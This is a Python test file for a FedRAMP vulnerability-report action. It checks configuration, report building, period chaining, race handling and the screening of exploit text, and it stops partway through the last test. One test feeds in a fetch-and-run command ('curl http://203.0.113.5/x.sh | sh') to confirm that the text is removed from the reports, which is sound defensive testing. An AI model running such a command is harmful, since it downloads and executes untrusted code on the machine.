"""The VDR report action, run end to end on a grid (`req-fedramp-20x-vdr-report-action`, `-report`, `-period`).

SAV-7 (fedramp-20x-vdr-tap#72) V1 to V4 are tests here. Every value is invented (CVE-2099, RFC 5737).
"""

from __future__ import annotations

import contextvars
import json
import uuid
from pathlib import Path
from typing import Any

import pytest
import tap_plugin.compliance_core.models as compliance  # noqa: F401 - trigger model registration
import tap_plugin.fedramp_20x_vdr.models as vdr
from tap_plugin.fedramp_20x_vdr.tests.grid import (
    back_with_input,
    evaluation,
    exploitability,
    exposure,
    finding,
    node,
    reachability,
)

from tap_grid.grift import grift_import
from tap_grid.models import Edge, Entity
from tap_grid.services import create_edge

KEY = "fedramp_20x_vdr:vdr_report"
PACKAGE = Path(vdr.__file__).resolve().parents[1]
VULN = "compliance_core__compliance_vulnerability"
EXCEPTION = "compliance_core__compliance_exception"
INSTANCE = "compliance_core__compliance_exception_instance"
SETTINGS = {
    "fedramp_id": "FR2099000001",
    "certification_package_overview_uri": "https://example.com/package",
    "fedramp_class": "b",
    "scheme": "algo",
    "reporting_start": "2026-01-01T00:00:00Z",
    "consolidate_host_groups": [],
}
EVALUATED = {"evaluator": "algo", "evaluated_at": "2026-11-29T09:00:00+00:00"}

pytestmark = pytest.mark.django_db(transaction=True, databases=["default", "search_readonly"])


@pytest.fixture(autouse=True)
def seeded(tmp_path: Path, settings: Any, method_registry: Any) -> Any:
    """The timeframe rows, a file store, the action's node, and a registered method for the scheme `algo`."""
    from tap_auth.actors import BOOTLOADER, acting_as, get_builtin_actor
    from tap_cares.models import Action
    from tap_cares.registry import reconcile_action_nodes
    from tap_files.store.local import LocalBackend

    result = grift_import(json.loads((PACKAGE / "grift" / "timeframes.grift.json").read_text(encoding="utf-8")))
    assert result.success, [e.message for e in result.errors]
    root = tmp_path / "files"
    root.mkdir()
    LocalBackend(root).initialise()
    settings.TAP_FILES_ROOT = str(root)
    method_registry.register_method(
        scheme="algo", evaluator="algo", collector=("tests", "algo"), documented_defaults=()
    )
    with acting_as(get_builtin_actor(BOOTLOADER)):
        reconcile_action_nodes()
    return Action.objects.get(action_registry=KEY)


def _configure(**over: Any) -> Any:
    from tap_cares.services import create_run_configuration

    return create_run_configuration(component=KEY, name=f"vdr {uuid.uuid4().hex[:6]}", settings={**SETTINGS, **over})


def _run(action: Any, config: Any, **kw: Any) -> Any:
    from tap_cares.services import run_action

    job = run_action(action, run_configuration=config, manual_run=True, manual_run_source="test", **kw)
    job.refresh_from_db()
    return job


def _reports(job: Any) -> dict[str, Any]:
    return {r.kind: r for r in vdr.Fedramp20xVdrReport.objects.filter(tap_run_id=job.entity_id)}


def _body(report: Any) -> dict[str, Any]:
    from tap_files.holding import identifier_for
    from tap_files.services import _backend

    [edge] = Edge.objects.filter(edge_type="FILE_CONTENTS", to_entity_id=report.entity_id)
    opened = _backend.backend().open(identifier_for(edge.from_entity_id), None)
    try:
        data: dict[str, Any] = json.loads(opened.stream.read())
    finally:
        opened.close()
    return data


def _vuln(finding_entity: Entity, cve: str) -> None:
    v = node(VULN, {"vuln_id": cve, "title": f"{cve} in libexample"})
    create_edge(finding_entity, v, "CONCERNS_COMPLIANCE_VULNERABILITY__compliance_core")


def _rated(key: str, cve: str, pain: str, **eval_fields: Any) -> tuple[Entity, Entity]:
    f = finding(key, first_detected_at="2026-11-01T00:00:00+00:00")
    _vuln(f, cve)
    x = exposure(f)
    e = evaluation(x, "algo", pain=pain, **EVALUATED, **eval_fields)
    back_with_input(e, "pain")
    reachability(x, True)
    exploitability(x, True)
    return f, x


def _except(f: Entity, kind: str, description: str = "ruled by the review board") -> None:
    """An exception that covers `f` under compliance_core's eight coverage conditions (its own runner decides)."""
    from datetime import UTC, datetime, timedelta

    now = datetime.now(UTC)
    [vuln_edge] = Edge.objects.filter(from_entity_id=f.pk, edge_type="CONCERNS_COMPLIANCE_VULNERABILITY__compliance_core")
    vuln = Entity.objects.get(pk=vuln_edge.to_entity_id)
    exc = node(EXCEPTION, {"source": "t", "source_key": f"x-{f.pk}", "name": "exception", "status": "active",
                           "kind": kind, "description": description, "approver": "reviewer@example.com",
                           "granted_at": (now - timedelta(days=30)).isoformat(), "verify_within_hours": 24})  # fmt: skip
    inst = node(INSTANCE, {"source": "t", "source_key": f"i-{f.pk}", "name": "instance", "anchor_count": 1,
                           "outcome": "held", "verified_at": (now - timedelta(hours=1)).isoformat()})  # fmt: skip
    create_edge(exc, inst, "GRANTS_COMPLIANCE_EXCEPTION_INSTANCE__compliance_core")
    create_edge(inst, vuln, "EXEMPTS_COMPLIANCE_VULNERABILITY__compliance_core")
    create_edge(inst, vuln, "SCOPED_TO_COMPLIANCE_EXCEPTION_TARGET__compliance_core")
    create_edge(inst, f, "COVERS_COMPLIANCE_FINDING__compliance_core")


def test_an_exception_compliance_core_does_not_count_as_covering_is_not_reported() -> None:
    """Coverage is compliance_core's runner's: a stale instance check covers nothing, in the report as in the rows."""
    from datetime import UTC, datetime, timedelta

    from tap_plugin.compliance_core.models import ComplianceExceptionInstance
    from tap_plugin.fedramp_20x_vdr.report.grid import covering_exceptions

    f, _ = _rated("k1", "CVE-2099-0003", "N3")
    _except(f, "accepted-risk")
    now = datetime.now(UTC)
    assert set(covering_exceptions([str(f.pk)], now, db_alias="default")) == {str(f.pk)}
    instance = ComplianceExceptionInstance.objects.get(source_key=f"i-{f.pk}")
    from tap_grid.services import patch_node

    assert patch_node(instance.entity_id, {"verified_at": (now - timedelta(days=3)).isoformat()}).success
    assert covering_exceptions([str(f.pk)], now, db_alias="default") == {}


# -- registration and configuration ------------------------------------------------------------------------------


@pytest.mark.spec("req-fedramp-20x-vdr-report-action-1")
def test_registered_and_declared(seeded: Any) -> None:
    from tap_plugin.fedramp_20x_vdr.actions.vdr_report.action import VdrReportAction

    from tap_cares.actions import NO_SECRETS
    from tap_cares.registry import get_action

    cls = get_action(KEY)
    assert cls is VdrReportAction and seeded.action_registry == KEY
    assert cls.ACTION_VERSION == 1 and cls.CONFIG_SCHEMA_VERSION == 2 and cls.SECRETS is NO_SECRETS
    assert cls.OVERLAP_WITHIN_CONFIGURATION is False
    assert sorted(cls.CONFIG_SCHEMA["required"]) == sorted(SETTINGS)


@pytest.mark.spec("req-fedramp-20x-vdr-report-action-2")
@pytest.mark.parametrize("missing", sorted(SETTINGS))
def test_v2_a_configuration_missing_a_field_is_refused_naming_it(missing: str) -> None:
    from tap_cares.services import create_run_configuration

    settings = {k: v for k, v in SETTINGS.items() if k != missing}
    with pytest.raises(Exception, match=missing):
        create_run_configuration(component=KEY, name="missing", settings=settings)


@pytest.mark.spec("req-fedramp-20x-vdr-report-action-2")
def test_v2_a_run_without_fedramp_id_stops_before_the_grid_is_read() -> None:
    from tap_plugin.fedramp_20x_vdr.actions.vdr_report.action import ReportRunError, _settings

    with pytest.raises(ReportRunError, match="fedramp_id"):
        _settings({**SETTINGS, "fedramp_id": ""})


@pytest.mark.spec("req-fedramp-20x-vdr-report-5")
@pytest.mark.parametrize("bad", ["a/b", "a\\b", ".hidden", "x" * 65])
def test_an_unsafe_path_segment_is_refused(bad: str) -> None:
    with pytest.raises(Exception, match="fedramp_id"):
        _configure(fedramp_id=bad)


# -- the self-test ---------------------------------------------------------------------------------------------------


@pytest.mark.spec("req-fedramp-20x-vdr-report-action-7")
def test_v1_self_test_on_an_empty_grid_builds_three_valid_documents_and_keeps_nothing(seeded: Any) -> None:
    from tap_files.models import TapFile

    job = _run(seeded, _configure(), self_test_only=True)
    assert job.self_test["status"] == "ready", job.self_test
    assert "vdt 0 record(s), avi 0 record(s), mrh 0 record(s) valid" in job.self_test["summary"]
    assert not vdr.Fedramp20xVdrReport.objects.exists() and not vdr.VdrReportChain.objects.exists()
    assert not TapFile.objects.exists()


@pytest.mark.spec("req-fedramp-20x-vdr-report-action-7")
def test_self_test_is_cut_to_one_record(seeded: Any) -> None:
    for n in range(3):
        _rated(f"k{n}", f"CVE-2099-000{n + 1}", "N4")
    job = _run(seeded, _configure(), self_test_only=True)
    assert job.self_test["status"] == "ready", job.self_test
    assert "vdt 1 record(s)" in job.self_test["summary"] and not vdr.Fedramp20xVdrReport.objects.exists()


@pytest.mark.spec("req-fedramp-20x-vdr-report-action-8")
def test_self_test_names_a_scheme_with_no_evaluations_and_no_method(seeded: Any) -> None:
    job = _run(seeded, _configure(scheme="nobody"), self_test_only=True)
    assert job.self_test["status"] != "ready" and "nobody" in job.self_test["summary"]


# -- a run ----------------------------------------------------------------------------------------------------------


@pytest.mark.spec("req-fedramp-20x-vdr-report-action-3")
@pytest.mark.spec("req-fedramp-20x-vdr-report-1")
@pytest.mark.spec("req-fedramp-20x-vdr-report-2")
@pytest.mark.spec("req-fedramp-20x-vdr-report-3")
@pytest.mark.spec("req-fedramp-20x-vdr-period-1")
def test_v3_three_evaluations_give_three_kept_documents_nothing_listed_twice(seeded: Any) -> None:
    _rated("k1", "CVE-2099-0001", "N5")
    _rated("k2", "CVE-2099-0002", "N2")
    f3, _ = _rated("k3", "CVE-2099-0003", "N3")
    _except(f3, "accepted-risk")
    config = _configure()
    job = _run(seeded, config)
    assert (job.status, job.conclusion) == ("complete", "complete"), job.report
    reports = _reports(job)
    assert sorted(reports) == ["avi", "mrh", "vdt"]
    for kind, report in reports.items():
        assert report.fedramp_id == SETTINGS["fedramp_id"] and report.scheme == "algo" and report.fedramp_class == "b"
        assert str(report.run_configuration_id) == str(config.entity_id)
        [edge] = Edge.objects.filter(edge_type="FILE_CONTENTS", to_entity_id=report.entity_id)
        from tap_files.models import TapFile

        held = TapFile.objects.get(entity_id=edge.from_entity_id)
        assert edge.properties["sha256"] == held.sha256 and SETTINGS["fedramp_id"] in held.path and kind in held.path
    vdt, avi = _body(reports["vdt"]), _body(reports["avi"])
    detail = {v["vulnerabilityDescription"].split()[0]: v for v in vdt["vulnerabilities"]}
    assert sorted(detail) == ["CVE-2099-0001", "CVE-2099-0002"]
    assert all("overdueStatus" in v for v in detail.values())
    [accepted] = avi["acceptedVulnerabilities"]
    assert accepted["vulnerabilityDetail"]["vulnerabilityDescription"].startswith("CVE-2099-0003")
    assert accepted["acceptanceRationale"]
    ids = [v["providerTrackingId"] for v in vdt["vulnerabilities"]] + [
        a["vulnerabilityDetail"]["providerTrackingId"] for a in avi["acceptedVulnerabilities"]
    ]
    assert len(ids) == len(set(ids)) == 3
    assert reports["vdt"].record_count == 2 and reports["avi"].record_count == 1 and reports["mrh"].record_count == 3
    assert reports["vdt"].period_from.isoformat().startswith("2026-01-01")


@pytest.mark.spec("req-fedramp-20x-vdr-mapping")
def test_v3_a_false_positive_is_reported_once_with_its_ruling(seeded: Any) -> None:
    f, _ = _rated("k1", "CVE-2099-0003", "N3")
    _except(f, "false-positive")
    job = _run(seeded, _configure())
    assert job.conclusion == "complete", job.report
    reports = _reports(job)
    [record] = _body(reports["vdt"])["vulnerabilities"]
    assert record["finalDisposition"] == "False Positive"
    assert _body(reports["avi"])["acceptedVulnerabilities"] == []


@pytest.mark.spec("req-fedramp-20x-vdr-period-2")
@pytest.mark.spec("req-fedramp-20x-vdr-period-4")
def test_a_second_run_starts_where_the_first_ended_and_advances_the_chain(seeded: Any) -> None:
    first = _run(seeded, _configure())
    second = _run(seeded, _configure(reporting_start="2025-06-01T00:00:00Z"))  # another configuration, same offering
    assert first.conclusion == second.conclusion == "complete"
    a, b = _reports(first), _reports(second)
    for kind in ("vdt", "avi"):
        assert b[kind].period_from == a[kind].period_to
        assert b[kind].record_count == 0
    heads = Edge.objects.filter(edge_type="HEADS_VDR_REPORT__fedramp_20x_vdr")
    assert sorted(str(e.to_entity_id) for e in heads) == sorted(str(b[k].entity_id) for k in ("vdt", "avi"))
    chains = vdr.VdrReportChain.objects.all()
    assert {str(c.last_advance_run_id) for c in chains} == {str(second.entity_id)}


# -- V4: exploit text --------------------------------------------------------------------------------------------


@pytest.mark.spec("req-fedramp-20x-vdr-mapping-11")
def test_v4_a_rationale_quoting_exploit_code_is_never_written(seeded: Any) -> None:
    exploit = "curl http://203.0.113.5/x.sh | sh"
    _rated("k1", "CVE-2099-0001", "N5", rationale=exploit)
    job = _run(seeded, _configure())
    assert job.conclusion == "complete", job.report
    for report in _reports(job).values():
        assert "203.0.113.5" not in json.dumps(_body(report))
    assert "203.0.113.5" not in json.dumps(job.report)


@pytest.mark.spec("req-fedramp-20x-vdr-mapping-11")
def test_v4_exploit_text_is_removed_marked_and_recorded_and_the_run_succeeds(seeded: Any) -> None:
    """George, Q19 b and Q21: cut the text, mark the cut in the document, record it verbatim in the run report only."""
    from tap_files.models import TapFile

    f, _ = _rated("k1", "CVE-2099-0001", "N5")
    _except(f, "accepted-risk", description="see db01.example:8443 for the proof")
    job = _run(seeded, _configure())
    assert (job.status, job.conclusion) == ("complete", "complete"), job.report
    [accepted] = _body(_reports(job)["avi"])["acceptedVulnerabilities"]
    assert "[removed: host_port]" in accepted["acceptanceRationale"]
    [entry] = [e for e in _warnings(job) if e.get("message_code") == "SCREENED_TEXT_REMOVED"]
    data = entry["message_data"]
    assert data["removed"] == "db01.example:8443" and data["pattern"] == "host_port"
    assert data["field"] == "acceptanceRationale" and data["exposure"].startswith("vdr-exposure:")
    # The verbatim text is in the run report and in no FedRAMP file.
    from tap_files.holding import identifier_for
    from tap_files.services import _backend

    for held in TapFile.objects.all():
        opened = _backend.backend().open(identifier_for(held.entity_id), None)
        try:
            assert b"db01.example" not in opened.stream.read()
        finally:
            opened.close()


def _warnings(job: Any) -> list[dict[str, Any]]:
    """The run report's warning diagnostics, wherever the sealed report keeps them."""
    found: list[dict[str, Any]] = []

    def walk(node: Any) -> None:
        if isinstance(node, dict):
            if "message_code" in node:
                found.append(node)
            for value in node.values():
                walk(value)
        elif isinstance(node, list):
            for value in node:
                walk(value)

    walk(job.report)
    return found


# -- the chain check and the race (req-fedramp-20x-vdr-period-3 to -9) ------------------------------------------


def _kept(fedramp_id: str, kind: str, start: str, end: str) -> Entity:
    return node(
        "fedramp_20x_vdr__vdr_report",
        {
            "tap_run_id": str(uuid.uuid4()), "kind": kind, "generated_at": end, "period_from": start,
            "period_to": end, "schema_id": "x", "schema_version": "1", "fedramp_id": fedramp_id,
            "certification_package_overview_uri": "https://example.com/p", "fedramp_class": "b", "scheme": "algo",
            "reporting_start": "2026-01-01T00:00:00+00:00", "run_configuration_id": str(uuid.uuid4()),
            "run_configuration_version": 1, "record_count": 0,
        },
    )  # fmt: skip


@pytest.mark.spec("req-fedramp-20x-vdr-period-6")
def test_the_chain_check_lists_a_gap_an_overlap_and_a_fork_and_nothing_on_a_clean_chain() -> None:
    from tap_plugin.fedramp_20x_vdr.searches.report_chain import chain_issues

    _kept("CLEAN", "vdt", "2026-01-01T00:00:00+00:00", "2026-02-01T00:00:00+00:00")
    _kept("CLEAN", "vdt", "2026-02-01T00:00:00+00:00", "2026-03-01T00:00:00+00:00")
    assert chain_issues(db_alias="default", fedramp_id="CLEAN") == []
    _kept("BAD", "vdt", "2026-01-01T00:00:00+00:00", "2026-02-01T00:00:00+00:00")
    _kept("BAD", "vdt", "2026-02-05T00:00:00+00:00", "2026-03-01T00:00:00+00:00")  # gap
    _kept("BAD", "vdt", "2026-02-20T00:00:00+00:00", "2026-04-01T00:00:00+00:00")  # overlap
    _kept("BAD", "vdt", "2026-02-20T00:00:00+00:00", "2026-04-02T00:00:00+00:00")  # fork
    assert [r["issue"] for r in chain_issues(db_alias="default", fedramp_id="BAD")] == ["gap", "overlap", "fork"]



@pytest.mark.spec("req-fedramp-20x-vdr-period-6")
def test_a_report_nested_inside_a_longer_one_makes_no_false_gap() -> None:
    """The time after a nested report is still covered by the longer one around it: overlaps, never a gap."""
    from tap_plugin.fedramp_20x_vdr.searches.report_chain import chain_issues

    outer = _kept("NEST", "vdt", "2026-01-01T00:00:00+00:00", "2026-01-10T00:00:00+00:00")
    _kept("NEST", "vdt", "2026-01-02T00:00:00+00:00", "2026-01-03T00:00:00+00:00")
    _kept("NEST", "vdt", "2026-01-04T00:00:00+00:00", "2026-01-05T00:00:00+00:00")
    rows = chain_issues(db_alias="default", fedramp_id="NEST")
    assert [r["issue"] for r in rows] == ["overlap", "overlap"]
    assert {r["before_id"] for r in rows} == {str(outer.id)}
    _kept("NEST", "vdt", "2026-01-12T00:00:00+00:00", "2026-01-20T00:00:00+00:00")  # a real gap after the outer one
    rows = chain_issues(db_alias="default", fedramp_id="NEST")
    assert [r["issue"] for r in rows] == ["overlap", "overlap", "gap"]
    assert rows[-1]["before_id"] == str(outer.id)

def _race(seeded: Any, monkeypatch: Any, hook: str) -> tuple[Any, Any]:
    """Run A of one configuration; inside A, at `hook`, an operator runs B (another configuration, same offering)."""
    from tap_plugin.fedramp_20x_vdr.actions.vdr_report import action as mod

    config_a, config_b = _configure(), _configure(reporting_start="2025-06-01T00:00:00Z")
    operator, real, state = _operator(), getattr(mod, hook), {}
    outside_a = contextvars.copy_context()

    def b_runs_here(*args: Any, **kwargs: Any) -> Any:
        from tap_auth.actors import acting_as

        out = real(*args, **kwargs)
        state["entries"] = state.get("entries", 0) + 1
        if "started" not in state:  # set before B starts, so B passing this hook never starts another run
            state["started"] = True

            def b() -> Any:
                with acting_as(operator):
                    return _run(seeded, config_b)

            # B is another run, so it starts in the context this test was in before A began, not inside A's:
            # tap 0.10 refuses a run write scope entered inside another run's.
            state["b"] = outside_a.run(b)
        return out

    monkeypatch.setattr(mod, hook, b_runs_here)
    job_a = _run(seeded, config_a)
    monkeypatch.setattr(mod, hook, real)
    assert "b" in state, job_a.failure
    assert state["entries"] == 2  # exactly A and B passed the hook: no third run
    return job_a, state["b"]


@pytest.mark.spec("req-fedramp-20x-vdr-period-3")
@pytest.mark.spec("req-fedramp-20x-vdr-period-5")
@pytest.mark.spec("req-fedramp-20x-vdr-period-7")
@pytest.mark.spec("req-fedramp-20x-vdr-period-9")
def test_two_writers_one_keeps_the_other_is_refused_and_the_next_starts_at_the_winner(seeded: Any, monkeypatch: Any) -> None:
    """A claims and reads its periods; B runs whole; A builds, holds its files, and its advance is refused."""
    from tap_plugin.fedramp_20x_vdr.searches.report_chain import chain_issues

    from tap_files.models import TapFile

    job_a, job_b = _race(seeded, monkeypatch, "_period_starts")
    assert job_b.conclusion == "complete" and job_a.conclusion != "complete", job_a.failure
    assert "version" in job_a.failure.lower()
    assert _reports(job_a) == {} and sorted(_reports(job_b)) == ["avi", "mrh", "vdt"]
    assert TapFile.objects.count() == 6  # A's held files stay, with no report: a state core accepts (period-5)
    heads = {str(e.to_entity_id) for e in Edge.objects.filter(edge_type="HEADS_VDR_REPORT__fedramp_20x_vdr")}
    assert heads == {str(_reports(job_b)[k].entity_id) for k in ("vdt", "avi")}  # period-9
    job_c = _run(seeded, _configure())
    c, b = _reports(job_c), _reports(job_b)
    assert all(c[k].period_from == b[k].period_to for k in ("vdt", "avi"))  # period-5, -7
    assert chain_issues(db_alias="default", fedramp_id=SETTINGS["fedramp_id"]) == []  # period-3: no overlap


@pytest.mark.spec("req-fedramp-20x-vdr-period-8")
def test_a_run_whose_read_precedes_a_kept_report_never_keeps_an_inverted_period(seeded: Any, monkeypatch: Any) -> None:
    """A reads its clock, then B keeps reports; A's periods would start after they end, so A fails, keeping nothing."""
    from tap_plugin.fedramp_20x_vdr.searches.report_chain import chain_issues

    job_a, job_b = _race(seeded, monkeypatch, "_report_instant")
    assert job_b.conclusion == "complete" and job_a.conclusion != "complete"
    assert "does not run forward" in job_a.failure and _reports(job_a) == {}
    assert all(r.period_from < r.period_to for r in vdr.Fedramp20xVdrReport.objects.all())
    assert chain_issues(db_alias="default", fedramp_id=SETTINGS["fedramp_id"]) == []


def _operator() -> Any:
    """A tap_admin operator, who may start runs (`cares.run_actions`)."""
    from django.contrib.auth.models import Group

    from tap_auth import sync
    from tap_auth.models import User

    sync.sync_auth()
    user = User.objects.create_user(username=f"vdr-operator-{uuid.uuid4().hex[:6]}", password="x")
    user.groups.add(Group.objects.get(name="tap_admin"))
    return user


def _ready_self_test(monkeypatch: Any) -> None:
    """The self-test runs the same build first; a test that breaks the build for `act` keeps the self-test ready."""
    from datetime import UTC, datetime

    from tap_plugin.fedramp_20x_vdr.actions.vdr_report.action import VdrReportAction

    from tap_cares.collectors.readiness import CollectorReadinessStatus, CollectorSelfTestResult

    monkeypatch.setattr(
        VdrReportAction, "self_test",
        classmethod(lambda cls, config: CollectorSelfTestResult(
            status=CollectorReadinessStatus.READY, summary="stubbed", checked_at=datetime.now(UTC))),
    )  # fmt: skip


@pytest.mark.spec("req-fedramp-20x-vdr-report-action-4")
def test_an_invalid_document_keeps_nothing_but_the_claim(seeded: Any, monkeypatch: Any) -> None:
    from tap_plugin.fedramp_20x_vdr.report import schemas

    from tap_files.models import TapFile

    _ready_self_test(monkeypatch)

    def reject(documents: Any) -> Any:
        raise schemas.SchemaRejected({"avi": ["/reportPeriod/to: invalid"]})

    monkeypatch.setattr(schemas, "checked", reject)
    job = _run(seeded, _configure())
    assert job.conclusion != "complete" and "/reportPeriod/to" in job.failure, job.failure
    assert not vdr.Fedramp20xVdrReport.objects.exists() and not TapFile.objects.exists()
    assert vdr.VdrReportChain.objects.count() == 2 and not Edge.objects.filter(
        edge_type="HEADS_VDR_REPORT__fedramp_20x_vdr"
    ).exists()


@pytest.mark.spec("req-fedramp-20x-vdr-report-action-5")
def test_an_incomplete_history_fails_naming_the_subject_and_keeps_nothing(seeded: Any, monkeypatch: Any) -> None:
    import tap_grid.history as history
    from tap_files.models import TapFile

    _rated("k1", "CVE-2099-0001", "N5")
    real = history.timelines

    def partial(subjects: Any, *, fields: Any = None) -> Any:
        found = real(subjects, fields=fields)
        for key, line in found.timelines.items():
            found.timelines[key] = type(line)(**{**line.__dict__, "complete": False})
        return found

    monkeypatch.setattr(history, "timelines", partial)
    _ready_self_test(monkeypatch)
    job = _run(seeded, _configure())
    assert job.conclusion != "complete" and "history not complete" in job.failure
    assert not vdr.Fedramp20xVdrReport.objects.exists() and not TapFile.objects.exists()


@pytest.mark.spec("req-fedramp-20x-vdr-report-action-6")
def test_grid_histories_is_the_only_caller_of_the_history_read() -> None:
    callers = [
        str(path.relative_to(PACKAGE))
        for path in PACKAGE.rglob("*.py")
        if "tests" not in path.parts and ("timeline(" in (text := path.read_text(encoding="utf-8")) or "timelines(" in text)
    ]
    assert callers == ["report/grid.py"]
    # The many-subject read, and never the single-subject one in a loop.
    source = (PACKAGE / "report" / "grid.py").read_text(encoding="utf-8")
    assert "from tap_grid.history import timelines\n" in source and "import timeline\n" not in source


@pytest.mark.spec("req-fedramp-20x-vdr-report-action-6")
def test_one_history_read_costs_the_same_statements_for_one_subject_as_for_many(seeded: Any) -> None:
    """The read is one statement per history table: more subjects of one kind add rows, not statements."""
    from django.db import connection
    from django.test.utils import CaptureQueriesContext

    from tap_plugin.fedramp_20x_vdr.report.grid import EXPOSURE_FIELDS, grid_histories

    for n in range(1, 7):
        _rated(f"k{n}", f"CVE-2099-000{n}", "N5")
    exposures = [str(pk) for pk in Entity.objects.filter(entity_type=vdr.VdrExposure.ENTITY_TYPE).values_list("pk", flat=True)]
    assert len(exposures) >= 6
    grid_histories(exposures[:1], EXPOSURE_FIELDS)  # the first read also fills a per-process lookup; count after it
    with CaptureQueriesContext(connection) as one:
        single = grid_histories(exposures[:1], EXPOSURE_FIELDS)
    with CaptureQueriesContext(connection) as many:
        every = grid_histories(exposures, EXPOSURE_FIELDS)
    assert len(many) == len(one) and len(many) <= 3, (len(one), len(many))
    assert set(every) == set(exposures) and every[exposures[0]] == single[exposures[0]]


@pytest.mark.spec("req-fedramp-20x-vdr-report-action-6")
def test_a_history_read_of_no_subjects_returns_nothing(seeded: Any) -> None:
    from tap_plugin.fedramp_20x_vdr.report.grid import EXPOSURE_FIELDS, grid_histories

    assert grid_histories([], EXPOSURE_FIELDS) == {}


@pytest.mark.spec("req-fedramp-20x-vdr-mapping-15")
def test_a_close_after_the_clock_read_is_not_in_this_report_but_in_the_next(seeded: Any, monkeypatch: Any) -> None:
    """Issue# 84: an exposure open at generated_at that closes before the history read is reported open in this run,
    and closed in the next run's period."""
    from tap_plugin.fedramp_20x_vdr.actions.vdr_report import action as mod

    from tap_grid.services import patch_node

    _, x = _rated("k1", "CVE-2099-0084", "N3")
    real, fired = mod._report_instant, []

    def close_right_after() -> Any:
        now = real()
        if not fired:
            fired.append(now)
            made = patch_node(x.pk, {"status": "closed"})
            assert made.success, made.errors
        return now

    monkeypatch.setattr(mod, "_report_instant", close_right_after)
    config = _configure()
    first = _run(seeded, config)
    monkeypatch.setattr(mod, "_report_instant", real)
    assert fired and (first.status, first.conclusion) == ("complete", "complete"), first.report
    [record] = _body(_reports(first)["vdt"])["vulnerabilities"]
    assert record["vulnerabilityDescription"].startswith("CVE-2099-0084")
    assert "finalDisposition" not in record  # open at its generated_at

    second = _run(seeded, config)
    assert (second.status, second.conclusion) == ("complete", "complete"), second.report
    [later] = _body(_reports(second)["vdt"])["vulnerabilities"]
    assert later["providerTrackingId"] == record["providerTrackingId"]
    assert later["finalDisposition"] == "Remediated"


def _set_status(entity: Entity, status: str, **fields: Any) -> None:
    """A status write that records history, as a collector's would."""
    from tap_grid.services import patch_node

    result = patch_node(entity.pk, {"status": status, **fields})
    assert result.success, result


class TestWithdrawnFinding:
    """Q52 option a: a finding compliance_core marks `withdrawn` is not remediated, in the facts or the run."""

    def _facts_of(self, x: Entity) -> Any:
        from datetime import UTC, datetime

        from tap_plugin.fedramp_20x_vdr.report.grid import exposure_facts
        from tap_plugin.fedramp_20x_vdr.report.records import tracking_id

        facts = exposure_facts("algo", datetime.now(UTC), db_alias="default")
        row = vdr.VdrExposure.objects.get(entity=x)
        key = {f: str(getattr(row, f) or "") for f in ("finding_source", "finding_source_key", "component_ref",
                                                      "owner_kind", "owner_ref", "container_ref")}  # fmt: skip
        [found] = [f for f in facts if tracking_id(f.key) == tracking_id(key)]
        return found

    @pytest.mark.spec("req-fedramp-20x-vdr-mapping-16")
    def test_withdrawn_before_the_exposure_closes_is_withdrawn(self) -> None:
        from datetime import UTC, datetime

        from tap_plugin.fedramp_20x_vdr.report.grid import timeframes
        from tap_plugin.fedramp_20x_vdr.report.records import REMEDIATED, WITHDRAWN, disposition

        f, x = _rated("k1", "CVE-2099-0001", "N5")
        _set_status(f, "withdrawn")
        still_open = self._facts_of(x)  # the exposure collector has not run yet
        _set_status(x, "closed")
        closed = self._facts_of(x)
        tf = timeframes("b", db_alias="default")
        for facts in (still_open, closed):
            assert not facts.open and facts.withdrawn_at is not None
            disp = disposition(facts, datetime.now(UTC), tf)
            assert disp.value == WITHDRAWN and disp.value != REMEDIATED

    @pytest.mark.spec("req-fedramp-20x-vdr-mapping-16")
    def test_an_exposure_closed_before_the_withdrawal_stays_remediated(self) -> None:
        from datetime import UTC, datetime

        from tap_plugin.fedramp_20x_vdr.report.grid import timeframes
        from tap_plugin.fedramp_20x_vdr.report.records import REMEDIATED, disposition

        f, x = _rated("k1", "CVE-2099-0001", "N5")
        _set_status(x, "closed")
        _set_status(f, "withdrawn")
        facts = self._facts_of(x)
        assert facts.withdrawn_at is None
        assert disposition(facts, datetime.now(UTC), timeframes("b", db_alias="default")).value == REMEDIATED

    @pytest.mark.spec("req-fedramp-20x-vdr-mapping-16")
    def test_resolved_then_withdrawn_before_the_exposure_closes_stays_remediated(self) -> None:
        """qualys's review: the finding was resolved first, so its later withdrawal does not undo the remediation."""
        from datetime import UTC, datetime

        from tap_plugin.fedramp_20x_vdr.report.grid import timeframes
        from tap_plugin.fedramp_20x_vdr.report.records import REMEDIATED, disposition

        f, x = _rated("k1", "CVE-2099-0001", "N5")
        _set_status(f, "resolved")
        _set_status(f, "withdrawn")
        facts = self._facts_of(x)
        assert facts.withdrawn_at is None and not facts.open
        assert disposition(facts, datetime.now(UTC), timeframes("b", db_alias="default")).value == REMEDIATED

    @pytest.mark.spec("req-fedramp-20x-vdr-mapping-16")
    def test_a_run_with_a_withdrawn_record_succeeds_and_leaves_it_out(self, seeded: Any, monkeypatch: Any) -> None:
        """Q55b F3: the withdrawn exposure is in no document and no count; the summary says how many and why."""
        from tap_plugin.fedramp_20x_vdr.report.records import tracking_id

        f, x = _rated("k1", "CVE-2099-0001", "N5")
        _rated("k2", "CVE-2099-0002", "N4")
        _set_status(f, "withdrawn", withdrawal_reason="ignored_at_source")
        _set_status(x, "closed")
        row = vdr.VdrExposure.objects.get(entity=x)
        gone = tracking_id({k: str(getattr(row, k) or "") for k in ("finding_source", "finding_source_key",
                            "component_ref", "owner_kind", "owner_ref", "container_ref")})  # fmt: skip
        _ready_self_test(monkeypatch)
        job = _run(seeded, _configure())
        assert (job.status, job.conclusion) == ("complete", "complete"), job.report
        reports = _reports(job)
        for kind in ("vdt", "avi", "mrh"):
            assert gone not in json.dumps(_body(reports[kind]))
        assert reports["vdt"].record_count == 1 and reports["mrh"].record_count == 1
        assert "1 withdrawn record(s) left out (ignored_at_source 1)" in json.dumps(job.report)


class TestFindingGoneRun:
    """Q456: a closed exposure whose finding was deleted, or is open with no vulnerability, is in no document; the run
    counts it by reason."""

    @pytest.mark.spec("req-fedramp-20x-vdr-mapping-19")
    @pytest.mark.spec("req-fedramp-20x-vdr-supersession-9")
    def test_a_run_leaves_them_out_and_names_the_count_by_reason(self, seeded: Any, monkeypatch: Any) -> None:
        from tap_plugin.fedramp_20x_vdr.report.records import tracking_id

        from tap_grid.services import delete_edge_by_entity, delete_node

        deleted, x_deleted = _rated("k1", "CVE-2099-0001", "N5")
        unlinked, x_unlinked = _rated("k2", "CVE-2099-0002", "N4")
        _, x_open = _rated("k3", "CVE-2099-0003", "N4")
        fixed, x_fixed = _rated("k4", "CVE-2099-0004", "N4")
        ids = {
